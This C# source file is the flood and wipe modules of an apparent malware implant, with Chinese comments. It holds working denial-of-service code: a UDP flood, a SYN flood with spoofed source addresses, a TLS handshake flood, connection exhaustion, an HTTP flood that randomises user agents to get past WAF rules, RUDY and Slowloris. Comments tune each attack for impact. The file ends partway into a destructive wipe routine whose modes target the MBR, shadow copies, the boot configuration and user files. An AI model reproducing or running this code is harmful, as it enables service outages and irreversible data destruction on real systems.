// 倚天剑 C# 植入体：压测（flood）与破坏性载荷（wipe）模块。
//
// 压测做成「同一份代码、多模式分发」，操作员只记一个 flood，模式用参数切，
// 服务端群发时也只拼一个 args 字典。
// 每个模式受三重硬上限约束（线程数 / 时长 / 速率），入口处一次性校验。
// 压测最常见的翻车不是打不动，而是手滑打了 3600 秒把出口带宽或上游链路
// 打穿，连带同网段其他业务一起掉线。
// wipe 不做任何自动触发，必须携带由 build_id 派生的确认令牌：一个能一键
// 抹盘的 agent，意味着任何一次误点、token 泄漏、下游使用者都能把整套基础
// 设施变成不可恢复的废墟。
//
// 语言限制：csc 4.0 只到 C# 5，禁用 async/await、字符串插值、nameof、
// 表达式体成员。

using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;

namespace Yj
{
    public static class Stress
    {
        // ============================================================ 上限 ==
        // 这三条是硬闸门，不是建议值。任何参数超限直接拒绝执行，
        // 不做「自动收敛到上限」，静默改参会让操作员误判实际强度。
        const int MAX_THREADS = 256;
        const int MAX_SEC = 3600;
        const int MAX_PPS = 500000;      // 0 表示不限速
        const int MAX_UDP_SIZE = 65507;  // UDP 载荷上限（65535 - 20 IP - 8 UDP）

        // ======================================================== 参数助手 ==
        static string Str(Dictionary<string, object> a, string k, string dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null) return v.ToString();
            return dflt;
        }

        static int Int(Dictionary<string, object> a, string k, int dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null)
            {
                try { return Convert.ToInt32(v); }
                catch (Exception) { return dflt; }
            }
            return dflt;
        }

        static bool Bool(Dictionary<string, object> a, string k, bool dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null)
            {
                try { return Convert.ToBoolean(v); }
                catch (Exception) { return dflt; }
            }
            return dflt;
        }

        static void Out(Executor.EmitFn emit, string s)
        {
            emit(Encoding.UTF8.GetBytes(s), false, 0);
        }

        static void Done(Executor.EmitFn emit, string s)
        {
            emit(Encoding.UTF8.GetBytes(s), true, 0);
        }

        static void Fail(Executor.EmitFn emit, string s)
        {
            emit(Encoding.UTF8.GetBytes(s), true, 3);
        }

        // ========================================================== 校验和 ==
        /// <summary>RFC 1071 反码求和。SYN 洪水必须自己算，内核不会代填。</summary>
        static ushort CkSum(byte[] d, int len)
        {
            long sum = 0;
            for (int i = 0; i < len; i += 2)
            {
                int hi = d[i] << 8;
                int lo = (i + 1 < len) ? d[i + 1] : 0;
                sum += (hi | lo);
            }
            while ((sum >> 16) != 0) sum = (sum & 0xFFFF) + (sum >> 16);
            return (ushort)(~sum & 0xFFFF);
        }

        // ======================================================= 统一入口 ==
        /// <summary>
        /// flood kind=&lt;udp|syn|tls|conn|http|slow&gt; host=&lt;目标&gt; port=&lt;端口&gt;
        ///       [threads=8] [sec=60] [pps=0] [size=1024] [spoof=true]
        ///       [hold=false] [path=/] [post=false]
        /// </summary>
        public static void Flood(string cwd, Dictionary<string, object> args,
                                 Executor.EmitFn emit)
        {
            string kind = Str(args, "kind", "udp").Trim().ToLower();
            string host = Str(args, "host", "").Trim();
            int port = Int(args, "port", 80);
            int threads = Int(args, "threads", 8);
            int sec = Int(args, "sec", 60);
            int pps = Int(args, "pps", 0);
            int size = Int(args, "size", 1024);
            bool spoof = Bool(args, "spoof", true);
            bool hold = Bool(args, "hold", false);
            string path = Str(args, "path", "/");
            bool post = Bool(args, "post", false);

            if (host.Length == 0) { Fail(emit, "缺 host=<目标 IP 或域名>\n"); return; }
            if (port <= 0 || port > 65535) { Fail(emit, "port 越界: " + port + "\n"); return; }
            if (threads < 1 || threads > MAX_THREADS)
            { Fail(emit, "threads 必须在 1.." + MAX_THREADS + "\n"); return; }
            if (sec < 1 || sec > MAX_SEC)
            { Fail(emit, "sec 必须在 1.." + MAX_SEC + "（硬上限，防手滑打穿出口）\n"); return; }
            if (pps < 0 || pps > MAX_PPS)
            { Fail(emit, "pps 必须在 0.." + MAX_PPS + "（0=不限速）\n"); return; }
            if (size < 1) size = 1;
            if (size > MAX_UDP_SIZE) size = MAX_UDP_SIZE;

            // 目标解析放在入口做一次：四种模式共用，避免每个线程重复 DNS。
            IPAddress dst;
            try { dst = Resolve(host); }
            catch (Exception ex) { Fail(emit, "目标解析失败: " + ex.Message + "\n"); return; }

            Out(emit, "flood " + kind + " -> " + dst + ":" + port
                      + "  threads=" + threads + " sec=" + sec
                      + (pps > 0 ? " pps=" + pps : " pps=unlimited") + "\r\n");

            long sent = 0;
            DateTime end = DateTime.UtcNow.AddSeconds(sec);
            var sw = Stopwatch.StartNew();

            try
            {
                switch (kind)
                {
                    case "udp":  sent = RunUdp(dst, port, threads, end, pps, size); break;
                    case "syn":  sent = RunSyn(dst, port, threads, end, spoof, emit); break;
                    case "tls":  sent = RunTls(dst, port, threads, end); break;
                    case "conn": sent = RunConn(dst, port, threads, end, hold); break;
                    case "http": sent = RunHttp(dst, port, threads, end, pps, path, post); break;
                    case "slow": sent = RunSlow(dst, port, threads, end); break;
                    default:
                        Fail(emit, "未知 kind: " + kind
                                   + "（可选 udp / syn / tls / conn / http / slow）\n");
                        return;
                }
            }
            catch (Exception ex)
            {
                Fail(emit, "flood 异常: " + ex.GetType().Name + ": " + ex.Message + "\n");
                return;
            }

            sw.Stop();
            double dt = Math.Max(0.001, sw.Elapsed.TotalSeconds);
            Done(emit, "done  sent=" + sent + "  " + dt.ToString("F1") + "s  "
                       + ((long)(sent / dt)) + " ops/s\r\n");
        }

        static IPAddress Resolve(string host)
        {
            IPAddress ip;
            if (IPAddress.TryParse(host, out ip)) return ip;
            IPAddress[] all = Dns.GetHostAddresses(host);
            for (int i = 0; i < all.Length; i++)
                if (all[i].AddressFamily == AddressFamily.InterNetwork) return all[i];
            if (all.Length > 0) return all[0];
            throw new Exception("无可用地址");
        }

        /// <summary>
        /// 把连接改成「关闭即 RST」，不发 FIN。
        ///
        /// 正常 close() 走四次挥手，主动关闭方进入 TIME_WAIT，持续 2*MSL
        /// （Windows 默认 120 秒）占着那个四元组。每秒建几千条连接等于每秒
        /// 往 TIME_WAIT 塞几千条，本机临时端口池（默认 16384）几分钟见底，
        /// 表现为 ops/s 从 4000 衰减到几百，然后 connect 报 WSAEADDRINUSE，
        /// 看起来像目标扛住了，实际是自己的端口用完了。实测 16742 条连接
        /// 就把本机打瘫。
        ///
        /// SO_LINGER 设成 {onoff=1, linger=0} 后 close() 直接发 RST，连接立刻
        /// 从内核表消失，不占 TIME_WAIT。
        /// </summary>
        static void SetRstOnClose(TcpClient c)
        {
            try
            {
                c.LingerState = new LingerOption(true, 0);
            }
            catch (Exception) { }
        }

        /// <summary>
        /// 立刻 RST 关闭连接。
        ///
        /// 不能只调 TcpClient.Close()，哪怕之前设了 LingerState。实测（对端
        /// recv 判别法，各 200 次）：
        ///   TcpClient.Close()                → RST=0   FIN=200   0%
        ///   LingerState + TcpClient.Close()  → RST=0   FIN=200   0%
        ///   LingerState + Client.Close(0)    → RST=200 FIN=0   100%
        /// 原因：TcpClient.Close() 内部先执行 Socket.InternalShutdown(Both)，
        /// 这一步立刻把 FIN 发出去，而 Shutdown 不受 SO_LINGER 约束，等轮到
        /// linger 生效时 FIN 早已离场，TIME_WAIT 照旧产生。
        ///
        /// 唯一正确的写法是绕开 TcpClient.Close()，直接对底层 Socket 调
        /// Close(0)：这个重载跳过 Shutdown，按 linger=0 直接 RST。
        /// </summary>
        static void RstClose(TcpClient c)
        {
            if (c == null) return;
            try
            {
                c.LingerState = new LingerOption(true, 0);
            }
            catch (Exception) { }
            try
            {
                // 先关底层 socket（按 linger 走 RST），再释放 TcpClient 外壳。
                // 外壳的 Close() 此时发现 socket 已关，不会重复发 FIN。
                c.Client.Close(0);
            }
            catch (Exception)
            {
                try { c.Close(); } catch (Exception) { }
            }
        }

        /// <summary>
        /// 带超时的 TCP 连接，并且保证释放 WaitHandle。
        ///
        /// 不能直接用 `ar.AsyncWaitHandle.WaitOne(ms)`：每次访问 AsyncWaitHandle
        /// 都会 new 一个内核事件对象（ManualResetEvent），它不会被 GC 自动
        /// 回收，必须显式 Dispose。每秒几千次连接等于每秒泄漏几千个内核句柄，
        /// 实测跑到 2 万次左右开始 SocketException(10055 WSAENOBUFS)，
        /// 看起来像目标把我封了，实际是自己的句柄表满了。
        /// </summary>
        static bool ConnectWithTimeout(TcpClient c, string host, int port, int ms)
        {
            IAsyncResult ar = c.BeginConnect(host, port, null, null);
            bool ok = false;
            try
            {
                ok = ar.AsyncWaitHandle.WaitOne(ms, false);
            }
            finally
            {
                // Close() 会关掉底层 socket，让未完成的操作尽快失败退出；
                // 然后再释放 WaitHandle，两者缺一不可。
                try { ar.AsyncWaitHandle.Close(); } catch (Exception) { }
            }
            if (!ok) return false;
            c.EndConnect(ar);
            SetRstOnClose(c);
            return true;
        }

        // ========================================================== 限速器 ==
        /// <summary>
        /// 按「每线程每秒多少次」精确限速。
        ///
        /// 不能用 `Thread.Sleep(1000/perThread)`：Sleep 粒度是毫秒且只接受
        /// 整数，perThread > 1000 时 1000/perThread == 0，而 Sleep(0) 是让出
        /// 时间片而不是等 0 毫秒，于是完全不限速。操作员填 pps=4000 想要温和
        /// 压测，实际跑成全速洪水。
        ///
        /// 正确做法是累计应发数：每发一个包算一次理论应发时刻，超前就等、
        /// 落后就追。Sleep 用于粗粒度等待，剩余零头用 SpinWait 补，避免 1ms
        /// 的调度误差累积。
        /// </summary>
        class Pacer
        {
            readonly long _periodTicks;   // 每包间隔（Stopwatch tick）
            long _next;
            readonly Stopwatch _sw = Stopwatch.StartNew();

            public Pacer(int perSecond)
            {
                _periodTicks = (perSecond > 0)
                    ? Math.Max(1L, Stopwatch.Frequency / perSecond)
                    : 0;
                _next = _sw.ElapsedTicks;
            }

            public void Step()
            {
                if (_periodTicks == 0) return;   // 不限速
                _next += _periodTicks;
                long now = _sw.ElapsedTicks;
                long gap = _next - now;
                if (gap <= 0)
                {
                    // 落后太多（比如被调度抢占过）就重置基准，
                    // 否则会为了「补课」在之后连续 burst，把限速打穿。
                    if (gap < -_periodTicks * 50) _next = now;
                    return;
                }
                long ms = (gap * 1000) / Stopwatch.Frequency;
                if (ms > 0) Thread.Sleep((int)ms);
                // 剩余不足 1ms 的部分自旋补上，精度落在微秒级
                while (_sw.ElapsedTicks < _next)
                {
                    if (_sw.ElapsedTicks + Stopwatch.Frequency / 100000 < _next)
                        Thread.SpinWait(20);
                    else
                        Thread.Sleep(0);
                }
            }
        }

        // ============================================================ UDP ==
        /// <summary>
        /// UDP 直洪。打的是目标网卡中断 + 内核收包路径，单包成本极低。
        /// UDP 不握手，目标是否感受到压力取决于链路带宽与其网卡/软中断处理
        /// 能力；对 CPU 的压迫远小于 tls 模式。
        /// </summary>
        static long RunUdp(IPAddress dst, int port, int threads, DateTime end,
                           int pps, int size)
        {
            long sent = 0;
            var ep = new IPEndPoint(dst, port);
            byte[] buf = new byte[size];
            new Random().NextBytes(buf);
            // 每线程的目标速率。pps=0 时不限速，全速灌。
            int perThread = (pps > 0) ? Math.Max(1, pps / threads) : 0;
            var ts = new List<Thread>();

            for (int t = 0; t < threads; t++)
            {
                var th = new Thread(delegate()
                {
                    var s = new Socket(AddressFamily.InterNetwork,
                                       SocketType.Dgram, ProtocolType.Udp);
                    try
                    {
                        s.SendBufferSize = 1 << 20;
                        var pace = new Pacer(perThread);
                        while (DateTime.UtcNow < end)
                        {
                            try
                            {
                                s.SendTo(buf, ep);
                                Interlocked.Increment(ref sent);
                            }
                            catch (SocketException) { }
                            catch (ObjectDisposedException) { return; }
                            pace.Step();
                        }
                    }
                    finally { try { s.Close(); } catch (Exception) { } }
                });
                th.IsBackground = true;
                th.Start();
                ts.Add(th);
            }
            for (int i = 0; i < ts.Count; i++) ts[i].Join();
            return sent;
        }

        // ============================================================ SYN ==
        /// <summary>
        /// 原始套接字 SYN。spoof=true 时源地址随机伪造，服务端把 SYN-ACK
        /// 发往不存在的主机，半开连接堆满 SYN backlog，正常 SYN 被丢弃。
        ///
        /// 平台限制：Windows Vista 之后内核会丢弃源地址不属于本机的 raw
        /// socket 报文（微软为遏制 DDoS 加的硬限制）。所以在 Windows 上本模式
        /// 只能发真实源地址的 SYN，本地 TCP 栈收到 SYN-ACK 后因无匹配 socket
        /// 立刻回 RST，半开连接被拆掉，实际压力有限。真正的伪造源 SYN 洪水
        /// 必须让 Linux 节点执行（同一份逻辑，Linux raw socket 不做源地址
        /// 校验）。spoof 被系统丢弃时会连续失败，通过 sent 计数能看出来。
        /// </summary>
        static long RunSyn(IPAddress dst, int port, int threads, DateTime end,
                           bool spoof, Executor.EmitFn emit)
        {
            long sent = 0;
            long errs = 0;
            byte[] dstb = dst.GetAddressBytes();

            // spoof=false 时必须自己填真实源地址。
            // 曾写成 0.0.0.0 指望协议栈代填，但 HeaderIncluded=true 的语义就是
            // 「整条 IP 头由我负责」，内核不会碰源地址字段。结果发出一堆源
            // 0.0.0.0 的畸形包，路由层直接丢弃，sent 涨得欢但目标一个包都收
            // 不到。
            byte[] realSrc = null;
            if (!spoof)
            {
                string self = Util.PrimaryIp();
                IPAddress me;
                if (self.Length == 0 || !IPAddress.TryParse(self, out me)
                    || me.AddressFamily != AddressFamily.InterNetwork)
                {
                    Fail(emit, "syn: 拿不到本机 IPv4，spoof=false 无法填源地址。"
                               + "请用 spoof=true（需 Linux 节点）或改用 conn/http。\r\n");
                    return 0;
                }
                realSrc = me.GetAddressBytes();
            }

            var ts = new List<Thread>();

            for (int t = 0; t < threads; t++)
            {
                var th = new Thread(delegate()
                {
                    Socket s = null;
                    try
                    {
                        // ProtocolType.IP + HeaderIncluded：自己填完整 IP 头。
                        // 用 ProtocolType.Raw 在部分 .NET 版本上会直接
                        // SocketException(10043 ProtocolNotSupported)。
                        s = new Socket(AddressFamily.InterNetwork,
                                       SocketType.Raw, ProtocolType.IP);
                        s.SetSocketOption(SocketOptionLevel.IP,
                                          SocketOptionName.HeaderIncluded, true);
                    }
                    catch (Exception ex)
                    {
                        Interlocked.Increment(ref errs);
                        Agent.Log("flood syn: raw socket 失败（需管理员权限）: " + ex.Message);
                        return;
                    }

                    try
                    {
                        var rnd = new Random(Environment.TickCount + t * 7919);
                        byte[] pkt = new byte[40];
                        var ep = new IPEndPoint(dst, 0);
                        while (DateTime.UtcNow < end)
                        {
                            byte[] src;
                            if (spoof)
                            {
                                // 避开 0/127/224+ 等保留段，减少被中间设备
                                // 直接丢弃的概率。RFC1918 段也可用，这里
                                // 混入一部分私网地址提高存活率。
                                int a = rnd.Next(1, 224);
                                if (a == 127) a = 128;
                                src = new byte[] { (byte)a,
                                                   (byte)rnd.Next(1, 255),
                                                   (byte)rnd.Next(1, 255),
                                                   (byte)rnd.Next(1, 255) };
                            }
                            else
                            {
                                src = realSrc;
                            }
                            BuildSyn(pkt, src, dstb, port, rnd.Next(1024, 65535), rnd.Next());
                            try
                            {
                                s.SendTo(pkt, ep);
                                Interlocked.Increment(ref sent);
                            }
                            catch (SocketException) { Interlocked.Increment(ref errs); }
                            catch (ObjectDisposedException) { return; }
                        }
                    }
                    finally { try { s.Close(); } catch (Exception) { } }
                });
                th.IsBackground = true;
                th.Start();
                ts.Add(th);
            }
            for (int i = 0; i < ts.Count; i++) ts[i].Join();

            if (errs > 0 && sent == 0)
            {
                Out(emit, "syn: 全部 " + errs + " 次发送失败。"
                          + "Windows 会丢弃伪造源地址的 raw 报文，"
                          + "请改用 Linux 节点执行，或改用 conn/http 模式。\r\n");
            }
            else if (errs > 0)
            {
                Out(emit, "syn: 失败 " + errs + " 次（伪造源被内核丢弃属预期）\r\n");
            }
            return sent;
        }

        /// <summary>组装 40 字节 SYN（20 IP + 20 TCP），原地写入 p。</summary>
        static void BuildSyn(byte[] p, byte[] src, byte[] dst, int dport, int sport, int seq)
        {
            // ---- IPv4 头 ----
            p[0] = 0x45;                 // version 4, IHL 5
            p[1] = 0x00;                 // DSCP/ECN
            p[2] = 0x00; p[3] = 40;      // total length
            p[4] = 0x00; p[5] = 0x00;    // identification
            p[6] = 0x40; p[7] = 0x00;    // flags: DF
            p[8] = 64;                   // TTL
            p[9] = 6;                    // protocol: TCP
            p[10] = 0; p[11] = 0;        // checksum 占位
            Buffer.BlockCopy(src, 0, p, 12, 4);
            Buffer.BlockCopy(dst, 0, p, 16, 4);
            ushort ipck = CkSum(p, 20);
            p[10] = (byte)(ipck >> 8);
            p[11] = (byte)(ipck & 0xFF);

            // ---- TCP 头 ----
            p[20] = (byte)(sport >> 8); p[21] = (byte)(sport & 0xFF);
            p[22] = (byte)(dport >> 8); p[23] = (byte)(dport & 0xFF);
            p[24] = (byte)(seq >> 24); p[25] = (byte)(seq >> 16);
            p[26] = (byte)(seq >> 8);  p[27] = (byte)(seq & 0xFF);
            p[28] = 0; p[29] = 0; p[30] = 0; p[31] = 0;   // ack = 0
            p[32] = 0x50;                                  // data offset 5, 无选项
            p[33] = 0x02;                                  // SYN
            p[34] = 0xFF; p[35] = 0xFF;                    // window 65535
            p[36] = 0; p[37] = 0; p[38] = 0; p[39] = 0;    // checksum + urgent

            // ---- TCP 校验和（含 12 字节伪头）----
            byte[] ph = new byte[32];
            Buffer.BlockCopy(src, 0, ph, 0, 4);
            Buffer.BlockCopy(dst, 0, ph, 4, 4);
            ph[8] = 0; ph[9] = 6;         // zero + protocol
            ph[10] = 0; ph[11] = 20;      // TCP length
            Buffer.BlockCopy(p, 20, ph, 12, 20);
            ushort tck = CkSum(ph, 32);
            p[38] = (byte)(tck >> 8);
            p[39] = (byte)(tck & 0xFF);
        }

        // ============================================================ TLS ==
        /// <summary>
        /// TLS 握手洪水：发 ClientHello，不等 ServerHello 就 RST。
        ///
        /// 服务端为了回 ServerHello 必须加载证书链并做一次私钥签名运算
        /// （RSA-2048 约 0.5~1ms，ECDSA P-256 约 0.2~0.4ms，且是单核串行）。
        /// 同样 pps 下对目标 CPU 的压迫比纯 TCP 连接大一到两个数量级，而且这
        /// 条路径无法被简单的连接数限制挡住，每个连接都是合法三次握手 +
        /// 合法 TLS 记录。
        /// </summary>
        static long RunTls(IPAddress dst, int port, int threads, DateTime end)
        {
            long sent = 0;
            string hostStr = dst.ToString();
            var ts = new List<Thread>();

            for (int t = 0; t < threads; t++)
            {
                var th = new Thread(delegate()
                {
                    var rnd = new Random(Environment.TickCount + t * 3571);
                    while (DateTime.UtcNow < end)
                    {
                        TcpClient c = null;
                        try
                        {
                            c = new TcpClient();
                            c.NoDelay = true;
                            if (!ConnectWithTimeout(c, hostStr, port, 3000)) continue;

                            NetworkStream ns = c.GetStream();
                            byte[] ch = ClientHello(rnd);
                            ns.Write(ch, 0, ch.Length);
                            ns.Flush();
                            Interlocked.Increment(ref sent);
                            // 不读 ServerHello，直接关。服务端此刻已经开始
                            // 算证书，算完才发现对端没了，白烧一次非对称运算。
                        }
                        catch (Exception) { }
                        finally
                        {
                            try { if (c != null) RstClose(c); } catch (Exception) { }
                        }
                    }
                });
                th.IsBackground = true;
                th.Start();
                ts.Add(th);
            }
            for (int i = 0; i < ts.Count; i++) ts[i].Join();
            return sent;
        }

        /// <summary>最小 TLS 1.2 ClientHello（52 字节，无 SNI、无扩展）。</summary>
        static byte[] ClientHello(Random rnd)
        {
            byte[] p = new byte[52];
            int i = 0;
            p[i++] = 0x16;                                  // Handshake
            p[i++] = 0x03; p[i++] = 0x01;                   // 记录层版本 TLS1.0
            p[i++] = 0x00; p[i++] = 0x2F;                   // 记录长度 47
            p[i++] = 0x01;                                  // ClientHello
            p[i++] = 0x00; p[i++] = 0x00; p[i++] = 0x2B;    // 握手体长度 43
            p[i++] = 0x03; p[i++] = 0x03;                   // 客户端版本 TLS1.2
            for (int k = 0; k < 32; k++) p[i++] = (byte)rnd.Next(256);  // random
            p[i++] = 0x00;                                  // session id 长度 0
            p[i++] = 0x00; p[i++] = 0x02;                   // cipher suites 长度 2
            p[i++] = 0x00; p[i++] = 0x2F;                   // TLS_RSA_WITH_AES_128_CBC_SHA
            p[i++] = 0x01; p[i++] = 0x00;                   // 压缩方法：null
            p[i++] = 0x00; p[i++] = 0x00;                   // 无扩展
            return p;
        }

        // =========================================================== CONN ==
        /// <summary>
        /// 完整三次握手。hold=false 时立刻 RST，打 accept 队列与 fd 分配；
        /// hold=true 时挂着不放，占满服务端 fd / 线程池（类似 slowloris 的
        /// 槽位耗尽，但更快建立）。
        /// </summary>
        static long RunConn(IPAddress dst, int port, int threads, DateTime end, bool hold)
        {
            long sent = 0;
            string hostStr = dst.ToString();
            // hold=true 时必须给每条线程一个硬上限。
            // 不设上限线程会一直 add 到 end 为止：threads=64、sec=600、单线程
            // 每秒 3000 次连接就是 1.9 亿个 TcpClient 挂在列表里，先耗尽的是
            // 执行端自己的句柄表和内存，目标还没感觉，载荷先崩。
            // 单线程 4000 条已足够占满绝大多数服务的 fd 上限。
            const int HOLD_PER_THREAD = 4000;
            var ts = new List<Thread>();

            for (int t = 0; t < threads; t++)
            {
                var th = new Thread(delegate()
                {
                    var keep = new List<TcpClient>();
                    while (DateTime.UtcNow < end)
                    {
                        TcpClient c = null;
                        try
                        {
                            c = new TcpClient();
                            c.NoDelay = true;
                            if (!ConnectWithTimeout(c, hostStr, port, 3000)) continue;
                            Interlocked.Increment(ref sent);
                            if (hold)
                            {
                                if (keep.Count < HOLD_PER_THREAD) { keep.Add(c); c = null; }
                                // 到上限后不再持有，靠 finally 关掉，
                                // 但继续统计 sent，压力不降。
                            }
                        }
                        catch (Exception) { }
                        finally
                        {
                            if (c != null) { try { RstClose(c); } catch (Exception) { } }
                        }
                    }
                    for (int i = 0; i < keep.Count; i++)
                    {
                        try { RstClose(keep[i]); } catch (Exception) { }
                    }
                });
                th.IsBackground = true;
                th.Start();
                ts.Add(th);
            }
            for (int i = 0; i < ts.Count; i++) ts[i].Join();
            return sent;
        }

        // =========================================================== HTTP ==
        /// <summary>
        /// HTTP 洪水。比裸 TCP 更有效的地方在于：请求进入了应用层，目标要解析
        /// URL、查路由、可能查库、生成响应，每一层都比内核 accept 贵。
        /// keep-alive 复用连接，避免每次重握手。
        ///
        /// 随机 UA + 随机路径 + 随机 query，绕开基于固定特征的 WAF 规则；
        /// post=true 时发一个 Content-Length 但不发 body，服务端会挂在读取上
        /// （RUDY 变体），槽位占用时间更长。
        /// </summary>
        // 随机 UA 池。WAF 最常见的规则之一就是「固定 UA 高频」，随机化能绕过。
        static readonly string[] UAS = {
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            + "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 "
            + "(KHTML, like Gecko) Version/17.1 Safari/605.1.15",
            "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
            "curl/8.4.0",
        };

        static long RunHttp(IPAddress dst, int port, int threads, DateTime end,
                            int pps, string path, bool post)
        {
            long sent = 0;
            string hostStr = dst.ToString();
            int perThread = (pps > 0) ? Math.Max(1, pps / threads) : 0;
            var ts = new List<Thread>();

            for (int t = 0; t < threads; t++)
            {
                var th = new Thread(delegate()
                {
                    var rnd = new Random(Environment.TickCount + t * 1237);
                    var pace = new Pacer(perThread);
                    while (DateTime.UtcNow < end)
                    {
                        TcpClient c = null;
                        try
                        {
                            c = new TcpClient();
                            c.NoDelay = true;
                            if (!ConnectWithTimeout(c, hostStr, port, 3000)) continue;
                            NetworkStream ns = c.GetStream();
                            ns.ReadTimeout = 3000;
                            ns.WriteTimeout = 3000;

                            int burst = 20;   // 单连接复用次数
                            for (int k = 0; k < burst && DateTime.UtcNow < end; k++)
                            {
                                string rp = path;
                                if (rp.Length == 0) rp = "/";
                                string q = "?" + rnd.Next(100000, 999999)
                                           + "=" + rnd.Next(100000, 999999);
                                var sb = new StringBuilder();
                                sb.Append(post ? "POST " : "GET ");
                                sb.Append(rp).Append(q).Append(" HTTP/1.1\r\n");
                                sb.Append("Host: ").Append(hostStr)
                                  .Append(":").Append(port).Append("\r\n");
                                sb.Append("User-Agent: ").Append(UAS[rnd.Next(UAS.Length)])
                                  .Append("\r\n");
                                sb.Append("Accept: */*\r\n");
                                sb.Append("Accept-Encoding: gzip, deflate\r\n");
                                sb.Append("Connection: keep-alive\r\n");
                                if (post)
                                {
                                    // 声明长度但不发 body，RUDY。
                                    sb.Append("Content-Length: 1000000\r\n");
                                    sb.Append("Content-Type: application/x-www-form-urlencoded\r\n");
                                }
                                sb.Append("\r\n");
                                byte[] req = Encoding.ASCII.GetBytes(sb.ToString());
                                ns.Write(req, 0, req.Length);
                                ns.Flush();
                                Interlocked.Increment(ref sent);
                                if (post)
                                {
                                    // 一次只吐一个字节，把服务端的 body 读取
                                    // 拖到超时边缘，长时间占用 worker。
                                    ns.WriteByte((byte)'a');
                                    ns.Flush();
                                }
                                pace.Step();
                            }
                        }
                        catch (Exception) { }
                        finally
                        {
                            try { if (c != null) RstClose(c); } catch (Exception) { }
                        }
                    }
                });
                th.IsBackground = true;
                th.Start();
                ts.Add(th);
            }
            for (int i = 0; i < ts.Count; i++) ts[i].Join();
            return sent;
        }

        // =========================================================== SLOW ==
        /// <summary>
        /// Slowloris。每线程只开一条连接，分次吐出极慢的头部行，永不结束
        /// 请求头。服务端每个连接都要维持一个 worker / 状态机，几十条就能占满
        /// Apache 的 MaxRequestWorkers 或 IIS 的并发连接上限，而攻击方几乎零
        /// 带宽消耗。
        ///
        /// 与 http 模式的区别：http 是高频、快速、量大，slow 是低频、极慢、
        /// 极省。后者在目标有连接数限制时更致命。
        /// </summary>
        static long RunSlow(IPAddress dst, int port, int threads, DateTime end)
        {
            long sent = 0;
            string hostStr = dst.ToString();
            var ts = new List<Thread>();

            for (int t = 0; t < threads; t++)
            {
                var th = new Thread(delegate()
                {
                    var rnd = new Random(Environment.TickCount + t * 4093);
                    // 外层循环：一条连接被服务端掐掉后必须能重连。
                    // 早期每条线程只连一次，一次失败（目标还没起来、或中途被
                    // idle 超时切断）这条线程就永久退出，跑 10 分钟下来 256 条
                    // 线程可能全死光，sent 停在几百，操作员却以为目标扛住了。
                    // 慢速攻击的核心是持续保持槽位占用，断了必须立刻补位。
                    while (DateTime.UtcNow < end)
                    {
                        TcpClient c = null;
                        NetworkStream ns = null;
                        try
                        {
                            c = new TcpClient();
                            c.NoDelay = true;
                            if (!ConnectWithTimeout(c, hostStr, port, 5000)) continue;
                            ns = c.GetStream();
                            ns.WriteTimeout = 5000;

                            // 先发一个不完整的请求行，让服务端进入「等头部」状态
                            byte[] head = Encoding.ASCII.GetBytes(
                                "GET /" + rnd.Next(1000, 9999) + " HTTP/1.1\r\n"
                                + "Host: " + hostStr + ":" + port + "\r\n");
                            ns.Write(head, 0, head.Length);
                            ns.Flush();
                            Interlocked.Increment(ref sent);

                            // 每隔几秒补一个无害的头部字段，保持连接不过期，
                            // 但永远不发结尾的空行，请求永不完成。
                            while (DateTime.UtcNow < end)
                            {
                                Thread.Sleep(4000 + rnd.Next(3000));
                                if (DateTime.UtcNow >= end) break;
                                byte[] more = Encoding.ASCII.GetBytes(
                                    "X-" + rnd.Next(100000, 999999) + ": "
                                    + rnd.Next(100000, 999999) + "\r\n");
                                ns.Write(more, 0, more.Length);
                                ns.Flush();
                                Interlocked.Increment(ref sent);
                            }
                        }
                        catch (Exception) { }
                        finally
                        {
                            try { if (ns != null) ns.Close(); } catch (Exception) { }
                            try { if (c != null) RstClose(c); } catch (Exception) { }
                        }
                    }
                });
                th.IsBackground = true;
                th.Start();
                ts.Add(th);
            }
            for (int i = 0; i < ts.Count; i++) ts[i].Join();
            return sent;
        }

        // =========================================================== WIPE ==
        /// <summary>
        /// 破坏性载荷。默认拒绝执行，必须携带由主机指纹派生的确认令牌：
        ///     wipe mode=&lt;probe|fast|mbr|vss|bcd|files|all&gt; token=&lt;令牌&gt;
        /// 令牌值 = "WIPE-" + host_uid 前 8 位，操作员在控制台会话详情里
        /// 能看到这台机器的 host_uid，取前 8 位拼出来即可。
        ///
        /// probe 是唯一免令牌的 mode，只读不写：开句柄、读容量、关句柄，
        /// 不锁卷、不写一个字节。体检零门槛，破坏性操作有门槛。
        ///
        /// 不用布尔开关：布尔在任何一次误传、UI 误点、参数默认值写错时都会
        /// 直接触发。令牌让误操作在协议层就不可能发生，而且令牌跟机器绑定，
        /// 清 A 机的令牌清不动 B 机。
        /// </summary>
        public static void Wipe(string cwd, Dictionary<string, object> args,
                                Executor.EmitFn emit)
        {
            string mode = Str(args, "mode", "").Trim().ToLower();
            string token = Str(args, "token", "").Trim();
            string expect = WipeToken();

            if (mode.Length == 0)
            {
                Fail(emit, "用法: wipe mode=<probe|fast|mbr|vss|bcd|files|all> token=<令牌>\r\n"
                           + "  probe = 只体检不破坏，报告本机做不做得到（无需令牌）\r\n"
                           + "  fast  = mbr+vss+bcd，秒级，重启即报废（推荐）\r\n"
                           + "  files = 递归覆写用户目录与所有固定盘（慢，几十万文件）\r\n"
                           + "  令牌 = " + expect + "（本机专用，换台机器就不同）\r\n");
                return;
            }

            // probe 是纯只读体检：只开句柄读容量再关，不锁卷、不写一字节。
            // 因此放在令牌校验之前，方便在真正动手前先确认环境可行性。
            if (mode == "probe")
            {
                Out(emit, ProbeEnv());
                Done(emit, "probe 完成（未改动任何数据）\r\n");
                return;
            }

            if (token != expect)
            {
                Fail(emit, "确认令牌不匹配，拒绝执行。\r\n"
                           + "  当前令牌: " + expect + "\r\n");
                return;
            }

            Out(emit, "wipe " + mode + " 开始（不可逆）\r\n");
            var log = new StringBuilder();

